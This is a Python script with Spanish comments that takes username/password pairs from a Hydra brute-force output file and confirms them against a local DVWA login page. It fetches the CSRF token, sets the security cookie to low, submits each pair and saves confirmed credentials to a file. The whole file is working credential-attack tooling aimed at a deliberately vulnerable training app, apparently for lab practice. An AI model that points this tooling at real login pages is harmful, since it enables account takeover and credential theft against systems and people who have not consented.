#!/usr/bin/env python3
# verify_and_welcome.py
# Verifica pares reportados por hydra (hydra_results.txt) contra DVWA
# Para cada par: hace GET /login.php -> extrae user_token -> POST /login.php con la misma sesión
# Si la respuesta contiene una cadena de éxito, imprime el mensaje solicitado y guarda la credencial en validos.txt

import re
import requests
import time
import sys
import os

HYDRA_OUT = "hydra_results.txt"
LOGIN_PAGE = "http://127.0.0.1:8081/login.php"
SUCCESS_STRINGS = [
    "Welcome to the password protected area",
    "You have logged in as",
    # Añade aquí otras cadenas que consideres éxito
]
TOKEN_RE = re.compile(r"name=['\"]user_token['\"].*?value=['\"]([^'\"]+)")

def parse_hydra_file(path):
    pairs = []
    if not os.path.exists(path):
        print(f"[!] No existe {path}. Ejecuta hydra primero.")
        return pairs
    with open(path, encoding="utf-8", errors="ignore") as fh:
        for line in fh:
            # Hydra suele imprimir: host: ... login: <user>   password: <pass>
            m = re.search(r"login:\s*(\S+)\s+password:\s*(\S+)", line)
            if m:
                pairs.append((m.group(1), m.group(2)))
    return pairs

def get_token_and_session():
    """Crea una sesión requests, marca security=low y obtiene user_token del login page."""
    s = requests.Session()
    s.cookies.set("security", "low")
    try:
        r = s.get(LOGIN_PAGE, timeout=8)
    except Exception as e:
        return None, None
    m = TOKEN_RE.search(r.text)
    token = m.group(1) if m else None
    return s, token

def verify_pair(u, p):
    """Verifica un par usuario/contraseña. Retorna (True,'ok') si es válido."""
    s, token = get_token_and_session()
    if not s or not token:
        return False, "no_token_or_session"
    data = {"username": u, "password": p, "user_token": token, "Login": "Login"}
    try:
        r = s.post(LOGIN_PAGE, data=data, allow_redirects=True, timeout=8)
    except Exception as e:
        return False, "request_error"
    text = r.text or ""
    for sstr in SUCCESS_STRINGS:
        if sstr.lower() in text.lower():
            return True, "ok"
    return False, "bad"

def main():
    pairs = parse_hydra_file(HYDRA_OUT)
    if not pairs:
        print("[!] No se encontraron pares en hydra_results.txt o el archivo está vacío.")
        sys.exit(1)

    print(f"[i] Verificando {len(pairs)} pares extraídos de {HYDRA_OUT}...\n")
    confirmed = []
    for idx, (u,p) in enumerate(pairs, 1):
        ok, reason = verify_pair(u, p)
        if ok:
            # Mensaje solicitado en caso de éxito
            print("Welcome to the password protected area")
            print(f"[+] CONFIRMADO -> {u}:{p}\n")
            confirmed.append((u,p))
        else:
            print(f"[-] NO -> {u}:{p}  ({reason})")
        # pequeña pausa para no sobrecargar el servidor
        time.sleep(0.1)

    if confirmed:
        with open("validos.txt","w",encoding="utf-8") as fh:
            for u,p in confirmed:
                fh.write(f"{u}:{p}\n")
        print(f"\n[i] Credenciales confirmadas guardadas en validos.txt ({len(confirmed)})")
    else:
        print("\n[i] No se confirmaron credenciales válidas.")

if __name__ == "__main__":
    main()
